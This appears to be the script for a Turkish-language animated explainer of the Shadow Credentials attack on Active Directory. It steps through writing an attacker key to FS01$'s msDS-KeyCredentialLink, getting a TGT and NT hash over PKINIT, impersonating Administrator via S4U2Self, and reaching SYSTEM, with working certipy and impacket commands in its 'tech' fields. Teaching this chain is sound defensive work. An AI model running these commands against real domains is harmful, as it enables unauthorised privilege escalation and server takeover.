/* Shadow Credentials akış animasyonu (motor: anim-core.js) */
KAnim((h) => {
  "use strict";
  const { $, op, pos, fade, alongPath, flyTo, pop, ring, pill, ticket, keyShape, renderZoom, reveal, wait, later, drawArc } = h;

  const Z = [
    {
      title: "Durum",
      hl: [[1]],
      rows: [
        [["elde              ", "t-m"], "jdoe (parola: Winter2025!)"],
        [["jdoe → FS01$      ", "t-m"], ["GenericWrite", "t-a"]],
        [["KeyCredentialLink ", "t-m"], "boş"],
        [],
        [["hedef             ", "t-m"], "FS01'e Administrator olarak erişim"],
      ],
    },
    {
      title: "LDAP · DC01:389",
      hl: [[1]],
      rows: [
        [["modify  ", "t-bold"], "CN=FS01,CN=Computers,DC=corp,DC=local"],
        [["  msDS-KeyCredentialLink", "t-a"]],
        ["    += saldırganın public key'i"],
        [],
        [["izin    ", "t-m"], "jdoe'nin GenericWrite yetkisi ", ["✓", "t-ok"]],
        [["Private key saldırganda kalır.", "t-m"]],
      ],
    },
    {
      title: "PKINIT · DC01:88",
      hl: [[3]],
      rows: [
        [["AS-REQ     ", "t-bold"], "cname = FS01$"],
        ["           saldırganın private key'iyle imzalı"],
        [],
        [["KDC  ", "t-m"], "key FS01$'ın listesinde mi? ", ["✓", "t-ok"]],
        [["AS-REP     ", "t-bold"], ["TGT", "t-b"], " · FS01$"],
        [["NT hash    ", "t-bold"], "8e3a5c1f9b2d47e0a6c4f1b8d3e9a275"],
      ],
    },
    {
      title: "S4U2Self · DC01:88",
      hl: [[3]],
      rows: [
        [["TGS-REQ    ", "t-bold"], "sname = FS01$"],
        ["           PA-FOR-USER = ", ["Administrator", "t-a"]],
        [],
        [["KDC  ", "t-m"], "FS01$ kendisi için istiyor ", ["✓", "t-ok"]],
        [["TGS-REP    ", "t-bold"], "Administrator → FS01$"],
        [["           sname cifs/fs01 olarak değiştirilir", "t-m"]],
      ],
    },
    {
      title: "Sonuç",
      hl: [[3, "ok"]],
      rows: [
        [["ticket  ", "t-m"], "Administrator → cifs/fs01"],
        [["$ ", "t-m"], "impacket-psexec -k -no-pass fs01.corp.local"],
        [["C:\\> ", "t-m"], "whoami"],
        [["nt authority\\system", "t-ok t-bold"]],
        [],
        [["Ne parola değişti ne de yeni hesap açıldı.", "t-m"]],
      ],
    },
  ];

  const DC = { x: 600, y: 196 };
  const FS = { x: 850, y: 196 };
  const ATTR = { x: 850, y: 290 };
  const RES_START = { x: 556, y: 214 };
  const RES_END = { x: 200, y: 214 };
  const SLOT = [{ x: 112, y: 409 }, { x: 240, y: 409 }, { x: 368, y: 409 }];

  const L = { req: $("lane-req"), res: $("lane-res") };
  const S = {
    att: $("n-att"), dc: $("n-dc"), fs: $("n-fs"), lanes: $("lanes"), laneLabel: $("lane-label"),
    loot: [$("loot-tgt"), $("loot-hash"), $("loot-st")], attr: $("fs-attr"),
    arcG: $("arc-g"), arc: $("arc"), arcLabel: $("arc-label"), fsOk: $("fs-ok"),
  };
  const setLane = (t) => { S.laneLabel.textContent = t; };
  const LOGIN = "Administrator olarak FS01'e giriş";

  function reset() {
    [S.att, S.dc, S.fs, S.lanes, ...S.loot, S.attr, S.arcG, S.fsOk].forEach((n) => op(n, 0));
    S.fsOk.style.transform = "";
    S.arcLabel.textContent = "";
    op(S.arcLabel, 1);
    setLane("");
  }

  function send(label) {
    const p = pill(label);
    return alongPath(p, L.req, 1000).then(() => { p.remove(); ring(DC); });
  }

  async function back(lock, slot) {
    const t = ticket(lock);
    pos(t, RES_START.x, RES_START.y, 0.75);
    op(t, 0);
    await fade(t, 1, 200);
    await alongPath(t, L.res, 1100, 0.75);
    await flyTo(t, RES_END, SLOT[slot], 700, { s0: 0.75, s1: 1, lift: 30 });
    t.remove();
    op(S.loot[slot], 1);
  }

  const steps = [
    {
      short: "Başlangıç",
      title: "Başlangıç: bir computer object'inde yazma yetkisi",
      body: "jdoe'nin FS01 computer object'i üzerinde {{genericwrite|GenericWrite}} yetkisi var. Bu yetki {{kcl|msDS-KeyCredentialLink}} attribute'una yazmayı da kapsar. Domain'deki DC'ler {{pkinit|PKINIT}} destekliyor.",
      final() {
        op(S.att, 1); op(S.dc, 1); op(S.fs, 0.35); op(S.lanes, 1);
        renderZoom(Z[0]);
      },
      async play() {
        const r = renderZoom(Z[0], true);
        await Promise.all([
          fade(S.att, 1, 500),
          later(150, () => fade(S.dc, 1, 500)),
          later(300, () => fade(S.fs, 0.35, 500)),
          later(450, () => fade(S.lanes, 1, 600)),
        ]);
        fade(r.hl[1], 1, 300);
        await reveal(r, 140);
      },
    },
    {
      short: "Key ekle",
      title: "FS01$'a saldırganın key'i eklenir",
      body: "Saldırgan kendi makinesinde bir key çifti üretir. Public key'i LDAP ile FS01$'ın msDS-KeyCredentialLink attribute'una ekler; private key kendisinde kalır. Attribute'taki mevcut key'ler silinmez.",
      tech: "certipy shadow auto -u jdoe@corp.local -p 'Winter2025!' -dc-ip 10.0.0.10 -account 'FS01$'",
      final() {
        setLane("LDAP · 389");
        op(S.attr, 1);
        renderZoom(Z[1]);
      },
      async play() {
        setLane("LDAP · 389");
        const r = renderZoom(Z[1], true);
        reveal(r.slice(0, 3), 200);
        fade(r.hl[1], 1, 300);
        await send("LDAP · modify FS01$");
        await wait(250);
        const k = keyShape("c-acc");
        pos(k, DC.x, DC.y);
        await flyTo(k, DC, ATTR, 900, { lift: 50 });
        k.remove();
        op(S.attr, 1);
        ring(FS);
        await reveal(r.slice(3), 220);
      },
    },
    {
      short: "PKINIT",
      title: "Key ile FS01$ adına TGT ve NT hash alınır",
      body: "Saldırgan private key'le imzalı bir {{pkinit|PKINIT}} isteğiyle FS01$ adına TGT ister. KDC isteği imzalayan key'in FS01$'ın listesinde olduğunu görür ve TGT verir. {{unpac|UnPAC-the-hash}} ile FS01$'ın NT hash'i de alınır. certipy shadow auto bu adımı da yapar ve sonunda eklediği key'i siler.",
      final() {
        setLane("Kerberos · 88");
        op(S.loot[0], 1); op(S.loot[1], 1); op(S.attr, 0);
        renderZoom(Z[2]);
      },
      async play() {
        setLane("Kerberos · 88");
        const r = renderZoom(Z[2], true);
        reveal(r.slice(0, 2), 180);
        await send("PKINIT · FS01$");
        await wait(300);
        fade(r.hl[3], 1, 300);
        reveal(r.slice(2, 5), 220);
        await back("c-krb", 0);
        fade(r[5], 1, 300);
        await fade(S.loot[1], 1, 400);
        await wait(300);
        await fade(S.attr, 0, 500);
      },
    },
    {
      short: "S4U2Self",
      title: "S4U2Self: Administrator adına FS01 ticket'ı",
      body: "Bir computer account kendi TGT'siyle {{s4u2self|S4U2Self}} yapıp kendisi için herhangi bir kullanıcı adına ticket alabilir. Ticket'taki servis adı şifrelenmediği için cifs/fs01 olarak değiştirilir ve FS01'de Administrator ticket'ı olarak kullanılır.",
      tech: "impacket-getST -self -impersonate Administrator -altservice cifs/fs01.corp.local -k -no-pass -dc-ip 10.0.0.10 'corp.local/FS01$'",
      final() {
        setLane("Kerberos · 88");
        op(S.loot[2], 1);
        renderZoom(Z[3]);
      },
      async play() {
        setLane("Kerberos · 88");
        const r = renderZoom(Z[3], true);
        reveal(r.slice(0, 2), 180);
        await send("S4U2Self · Administrator");
        await wait(300);
        fade(r.hl[3], 1, 300);
        reveal(r.slice(2), 220);
        await back("c-acc", 2);
      },
    },
    {
      short: "Sonuç",
      title: "Sonuç",
      body: "Ticket saldırganın oturumuna yüklenir ve FS01'e Administrator olarak bağlanılır. FS01$'ın parolası değişmediği ve yeni hesap açılmadığı için sunucuda bir değişiklik görünmez.",
      tech: "KRB5CCNAME=Administrator@cifs_fs01.corp.local@CORP.LOCAL.ccache impacket-psexec -k -no-pass fs01.corp.local",
      final() {
        setLane("");
        op(S.fs, 1); op(S.arcG, 1); op(S.fsOk, 1);
        S.arcLabel.textContent = LOGIN;
        renderZoom(Z[4]);
      },
      async play() {
        setLane("");
        const r = renderZoom(Z[4], true);
        fade(S.fs, 1, 600);
        op(S.arcG, 1);
        S.arcLabel.textContent = LOGIN;
        op(S.arcLabel, 0);
        fade(S.arcLabel, 1, 500);
        const k = keyShape("c-acc");
        await drawArc(S.arc, k);
        k.remove();
        ring(FS, "ok");
        await pop(S.fsOk);
        fade(r.hl[3], 1, 300);
        await reveal(r, 140);
      },
    },
  ];

  return { reset, steps };
});
